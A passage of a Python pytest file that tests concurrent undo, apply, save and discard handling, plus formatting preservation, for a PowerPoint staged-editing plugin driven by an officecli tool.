    original_sha = hashlib.sha256(original_bytes).hexdigest()
    _open_in_files(deck_path)

    begin_res = _run(
        dispatch(
            "workspace.begin_staged_binary_file_edit",
            {"path": str(deck_path), "visit_id": VISIT},
            object(),
        )
    )
    assert begin_res.editable is True
    grant_id = begin_res.grant_id
    staged_path = begin_res.staged_path
    assert grant_id and staged_path

    applied = _run(
        dispatch(
            "slides.apply_ops",
            {
                "grant_id": grant_id,
                "staged_path": staged_path,
                "ops": [{"op": "set_notes", "slideIndex": 1, "notes": "First edit"}],
            },
            object(),
        )
    ).model_dump()
    assert applied["undoDepth"] == 1
    hist = backend._get_history(grant_id)
    assert hist.last_good_snap is not None and hist.last_good_snap.is_file()

    real_replace = backend._replace_staged_atomically
    entered_event = threading.Event()
    resume_event = threading.Event()
    undo_errors: list[BaseException] = []

    def paused_failing_replace(gid: str, path: Path, data: bytes) -> None:
        if not entered_event.is_set():
            entered_event.set()
            assert resume_event.wait(timeout=5)
        raise OSError("injected write failure")

    monkeypatch.setattr(backend, "_replace_staged_atomically", paused_failing_replace)

    def run_undo() -> None:
        try:
            _run(
                dispatch(
                    "slides.apply_ops",
                    {
                        "grant_id": grant_id,
                        "staged_path": staged_path,
                        "ops": [{"op": "undo"}],
                    },
                    object(),
                )
            )
        except BaseException as exc:  # noqa: BLE001
            undo_errors.append(exc)

    t = threading.Thread(target=run_undo, daemon=True)
    t.start()
    assert entered_event.wait(timeout=5)

    # While Undo is paused mid-replace:
    # 1. staged_path is never 0-byte truncated in place.
    assert Path(staged_path).stat().st_size > 0
    # 2. Concurrent confirmed C30 save MUST refuse with stage_invalid & keep original intact.
    mid_save = _run(
        dispatch(
            "workspace.save_staged_binary_file_edit",
            {
                "grant_id": grant_id,
                "path": str(deck_path),
                "staged_path": staged_path,
                "action_id": "act-race-mid-undo",
                "confirmed": True,
                "visit_id": VISIT,
            },
            object(),
        )
    ).model_dump()
    assert mid_save["status"] == "refused"
    assert mid_save["refusal"] == "stage_invalid"
    assert hashlib.sha256(deck_path.read_bytes()).hexdigest() == original_sha
    assert deck_path.read_bytes() == original_bytes

    # 3. Concurrent slides.validate MUST return valid=False while stage is busy.
    mid_val = _run(
        dispatch(
            "slides.validate",
            {"grant_id": grant_id, "staged_path": staged_path},
            object(),
        )
    ).model_dump()
    assert mid_val["valid"] is False
    assert mid_val["errors"]

    # Resume Undo -> fails & taints grant.
    resume_event.set()
    t.join(timeout=5)
    assert not t.is_alive()
    monkeypatch.setattr(backend, "_replace_staged_atomically", real_replace)

    assert len(undo_errors) == 1
    assert isinstance(undo_errors[0], PluginCommandError)
    assert file_edit.get_binary_edit_grant_taint(grant_id) is not None
    assert hist.last_good_snap is not None and hist.last_good_snap.is_file()

    # Post-Undo save MUST STILL refuse (tainted) and original MUST remain byte-identical.
    post_save = _run(
        dispatch(
            "workspace.save_staged_binary_file_edit",
            {
                "grant_id": grant_id,
                "path": str(deck_path),
                "staged_path": staged_path,
                "action_id": "act-race-post-undo",
                "confirmed": True,
                "visit_id": VISIT,
            },
            object(),
        )
    ).model_dump()
    assert post_save["status"] == "refused"
    assert post_save["refusal"] == "stage_invalid"
    assert deck_path.read_bytes() == original_bytes

    discarded = _run(
        dispatch(
            "workspace.discard_binary_file_edit",
            {"grant_id": grant_id, "visit_id": VISIT},
            object(),
        )
    ).model_dump()
    assert discarded["discarded"] is True
    assert not Path(staged_path).parent.exists()


def test_concurrent_save_refused_during_normal_apply_ops_then_succeeds(
    tmp_path: Path, monkeypatch
):
    from lens_slides import backend

    deck_path = tmp_path / "apply-race-control.pptx"
    _create_fixture_pptx(deck_path)
    original_bytes = deck_path.read_bytes()
    _open_in_files(deck_path)

    begin_res = _run(
        dispatch(
            "workspace.begin_staged_binary_file_edit",
            {"path": str(deck_path), "visit_id": VISIT},
            object(),
        )
    )
    assert begin_res.editable is True
    grant_id = begin_res.grant_id
    staged_path = begin_res.staged_path
    assert grant_id and staged_path

    real_apply_single_op = backend._apply_single_op
    entered_event = threading.Event()
    resume_event = threading.Event()
    apply_results: list[dict] = []
    apply_errors: list[BaseException] = []

    def paused_apply_single_op(staged: Path, op_spec: dict, *, binary: Path) -> None:
        entered_event.set()
        assert resume_event.wait(timeout=5)
        real_apply_single_op(staged, op_spec, binary=binary)

    monkeypatch.setattr(backend, "_apply_single_op", paused_apply_single_op)

    def run_apply() -> None:
        try:
            res = _run(
                dispatch(
                    "slides.apply_ops",
                    {
                        "grant_id": grant_id,
                        "staged_path": staged_path,
                        "ops": [{"op": "set_notes", "slideIndex": 1, "notes": "Concurrent edit"}],
                    },
                    object(),
                )
            ).model_dump()
            apply_results.append(res)
        except BaseException as exc:  # noqa: BLE001
            apply_errors.append(exc)

    t = threading.Thread(target=run_apply, daemon=True)
    t.start()
    assert entered_event.wait(timeout=5)

    # While normal apply_ops is paused mid-mutation, C30 save MUST refuse immediately.
    mid_save = _run(
        dispatch(
            "workspace.save_staged_binary_file_edit",
            {
                "grant_id": grant_id,
                "path": str(deck_path),
                "staged_path": staged_path,
                "action_id": "act-race-mid-apply",
                "confirmed": True,
                "visit_id": VISIT,
            },
            object(),
        )
    ).model_dump()
    assert mid_save["status"] == "refused"
    assert mid_save["refusal"] == "stage_invalid"
    assert deck_path.read_bytes() == original_bytes

    resume_event.set()
    t.join(timeout=5)
    assert not t.is_alive()
    monkeypatch.setattr(backend, "_apply_single_op", real_apply_single_op)

    assert not apply_errors
    assert len(apply_results) == 1
    assert apply_results[0]["applied"] == 1
    assert apply_results[0]["slides"][0]["notes"] == "Concurrent edit"

    hist = backend._get_history(grant_id)
    assert hist.last_good_snap is not None and hist.last_good_snap.is_file()

    # Subsequent confirmed save succeeds cleanly and cleans up staging dir (including last_good_snap).
    final_save = _run(
        dispatch(
            "workspace.save_staged_binary_file_edit",
            {
                "grant_id": grant_id,
                "path": str(deck_path),
                "staged_path": staged_path,
                "action_id": "act-race-final-save",
                "confirmed": True,
                "visit_id": VISIT,
            },
            object(),
        )
    ).model_dump()
    assert final_save["status"] == "saved"
    assert final_save["written"] is True
    assert deck_path.read_bytes() != original_bytes
    assert not Path(staged_path).parent.exists()


def test_real_dispatch_discard_during_apply_ops_cleans_stage_and_history_on_exit(
    tmp_path: Path, monkeypatch
):
    from lens_slides import backend

    deck_path = tmp_path / "discard-handoff-real.pptx"
    _create_fixture_pptx(deck_path)
    original_bytes = deck_path.read_bytes()
    _open_in_files(deck_path)

    begin_res = _run(
        dispatch(
            "workspace.begin_staged_binary_file_edit",
            {"path": str(deck_path), "visit_id": VISIT},
            object(),
        )
    )
    assert begin_res.editable is True
    grant_id = begin_res.grant_id
    staged_path = begin_res.staged_path
    assert grant_id and staged_path
    staging_dir = Path(staged_path).parent

    # Perform 1 real apply_ops so history/ snapshots and last_good.pptx exist in staging_dir.
    first = _run(
        dispatch(
            "slides.apply_ops",
            {
                "grant_id": grant_id,
                "staged_path": staged_path,
                "ops": [{"op": "set_notes", "slideIndex": 1, "notes": "First edit"}],
            },
            object(),
        )
    ).model_dump()
    assert first["applied"] == 1
    hist = backend._get_history(grant_id)
    assert hist.last_good_snap is not None and hist.last_good_snap.is_file()
    assert len(hist.undo_stack) == 1 and hist.undo_stack[0].is_file()

    real_apply_single_op = backend._apply_single_op
    entered_event = threading.Event()
    resume_event = threading.Event()
    apply_results: list[dict] = []
    apply_errors: list[BaseException] = []

    def paused_apply_single_op(staged: Path, op_spec: dict, *, binary: Path) -> None:
        entered_event.set()
        assert resume_event.wait(timeout=5)
        real_apply_single_op(staged, op_spec, binary=binary)

    monkeypatch.setattr(backend, "_apply_single_op", paused_apply_single_op)

    def run_apply() -> None:
        try:
            res = _run(
                dispatch(
                    "slides.apply_ops",
                    {
                        "grant_id": grant_id,
                        "staged_path": staged_path,
                        "ops": [{"op": "set_notes", "slideIndex": 1, "notes": "Second edit"}],
                    },
                    object(),
                )
            ).model_dump()
            apply_results.append(res)
        except BaseException as exc:  # noqa: BLE001
            apply_errors.append(exc)

    t = threading.Thread(target=run_apply, daemon=True)
    t.start()
    assert entered_event.wait(timeout=5)

    # Invoke real workspace.discard_binary_file_edit while apply_ops holds stage_lock.
    discard_res = _run(
        dispatch(
            "workspace.discard_binary_file_edit",
            {"grant_id": grant_id, "visit_id": VISIT},
            object(),
        )
    ).model_dump()
    assert discard_res["discarded"] is True
    # Staging dir and history snapshots must stay intact while apply_ops is active.
    assert staging_dir.is_dir()
    assert Path(staged_path).is_file()
    assert hist.last_good_snap.is_file()

    # Resume apply_ops and wait for hold_binary_stage_lock to release & clean up.
    resume_event.set()
    t.join(timeout=5)
    assert not t.is_alive()
    monkeypatch.setattr(backend, "_apply_single_op", real_apply_single_op)

    assert not apply_errors
    assert len(apply_results) == 1
    # Once apply_ops exits, staging_dir (staged deck + all history/undo snapshots) is deleted.
    assert not staging_dir.exists()
    assert not Path(staged_path).exists()
    assert not hist.last_good_snap.exists()
    assert deck_path.read_bytes() == original_bytes

    retired_save = _run(
        dispatch(
            "workspace.save_staged_binary_file_edit",
            {
                "grant_id": grant_id,
                "path": str(deck_path),
                "staged_path": staged_path,
                "action_id": "act-after-slides-discard",
                "confirmed": True,
                "visit_id": VISIT,
            },
            object(),
        )
    ).model_dump()
    assert retired_save["status"] == "refused"
    assert retired_save["refusal"] == "retired"
    assert deck_path.read_bytes() == original_bytes


def test_editing_one_word_preserves_the_other_runs_link_and_bullet(tmp_path):
    import xml.etree.ElementTree as ET
    from zipfile import ZipFile

    deck = tmp_path / "formatted.pptx"
    _create_fixture_pptx(deck)
    binary = resolve_officecli_path()
    assert binary is not None
    shape = "/slide[1]/shape[@id=2]"
    paragraph = shape + "/paragraph[1]"
    try:
        run_officecli_json(
            ["add", str(deck), paragraph, "--type", "run", "--prop", "text= headline",
             "--prop", "bold=true", "--prop", "color=#FF0000", "--prop", "link=https://example.com"],
            binary=binary,
        )
        run_officecli_json(
            ["set", str(deck), paragraph, "--prop", "level=1", "--prop", "bullet=disc"],
            binary=binary,
        )
    finally:
        close_officecli_session(deck, binary=binary, strict=True)

    _open_in_files(deck)
    edit = _run(dispatch(
        "workspace.begin_staged_binary_file_edit",
        {"path": str(deck), "visit_id": VISIT},
        object(),
    )).model_dump()
    stage = {key: edit[key] for key in ("grant_id", "staged_path")}
    try:
        _run(dispatch("slides.apply_ops", {
            **stage,
            "ops": [{"op": "set_text", "dataPath": shape, "text": "Launch Deck summary"}],
        }, object()))
        with ZipFile(stage["staged_path"]) as pptx:
            slide = ET.fromstring(pptx.read("ppt/slides/slide1.xml"))
            relationships = ET.fromstring(pptx.read("ppt/slides/_rels/slide1.xml.rels"))
        p = slide.find(".//{*}sp/{*}txBody/{*}p")
        assert p.find("{*}pPr").get("lvl") == "1"
        assert p.find("{*}pPr/{*}buChar").get("char") == "•"
        runs = p.findall("{*}r")
        assert [run.find("{*}t").text for run in runs] == ["Launch Deck", " summary"]
        style = runs[1].find("{*}rPr")
        assert style.get("b") in {"1", "true"}
        assert style.find("{*}solidFill/{*}srgbClr").get("val") == "FF0000"
        link = style.find("{*}hlinkClick")
        link_id = link.get("{http://schemas.openxmlformats.org/officeDocument/2006/relationships}id")
        assert relationships.find(f"{{*}}Relationship[@Id='{link_id}']").get("Target").rstrip("/") == "https://example.com"
    finally:
        _run(dispatch(
            "workspace.discard_binary_file_edit",
            {"grant_id": edit["grant_id"], "visit_id": VISIT},
            object(),
        ))


def test_unknown_officecli_cannot_enable_first_slide():
    from lens_slides.officecli import require_supported_version

    for version in (None, "development", "1.0.169"):
        with pytest.raises(OfficeCliError):
            require_supported_version(version)


def test_empty_slide_list_requires_an_empty_presentation(tmp_path, monkeypatch):
    from lens_slides import officecli

    deck = tmp_path / "nonempty.pptx"
    _create_fixture_pptx(deck)
    exe = resolve_officecli_path()
    root = officecli.presentation_node(deck, binary=exe)
    assert root["childCount"] == 1
    monkeypatch.setattr(officecli, "get_node", lambda *a, **kw: root)
    root["children"] = []
    with pytest.raises(OfficeCliError):
        officecli.presentation_node(deck, binary=exe)
    root["childCount"] = 0
    with pytest.raises(OfficeCliError):
        officecli.presentation_node(deck, binary=exe)


@pytest.mark.parametrize("deleted_index", [0, 1])
def test_ambiguous_deletion_between_bold_and_linked_text_keeps_stage(tmp_path, deleted_index):
    deck = tmp_path / "repeated.pptx"
    _create_fixture_pptx(deck)
    binary = resolve_officecli_path()
    paragraph = "/slide[1]/shape[@id=2]/paragraph[1]"
    try:
        run_officecli_json(
            ["set", str(deck), paragraph + "/run[1]", "--prop", "text=A", "--prop", "bold=true"],
            binary=binary,
        )
        run_officecli_json(
            ["add", str(deck), paragraph, "--type", "run", "--prop", "text=A",
             "--prop", "link=https://example.com"], binary=binary,
        )
    finally:
        close_officecli_session(deck, binary=binary, strict=True)

    _open_in_files(deck)
    info = {"path": str(deck), "visit_id": VISIT}
    inspected = _run(dispatch("slides.inspect", info, object())).model_dump()
    title = next(el for el in inspected["slides"][0]["elements"] if el["kind"] == "title")
    text = title["text"]
    assert text == "AA"
    edit = _run(dispatch("workspace.begin_staged_binary_file_edit", info, object())).model_dump()
    stage = {key: edit[key] for key in ("grant_id", "staged_path")}
    try:
        path = Path(stage["staged_path"])
        before = path.read_bytes()
        remaining = text[:deleted_index] + text[deleted_index + 1:]
        with pytest.raises(PluginCommandError) as refused:
            _run(dispatch("slides.apply_ops", {
                **stage,
                "ops": [{"op": "set_text", "dataPath": title["dataPath"], "text": remaining}],
            }, object()))
        assert isinstance(refused.value.__cause__, OfficeCliError)
        assert path.read_bytes() == before == deck.read_bytes()
    finally:
        _run(dispatch("workspace.discard_binary_file_edit",
                      {"grant_id": edit["grant_id"], "visit_id": VISIT}, object()))
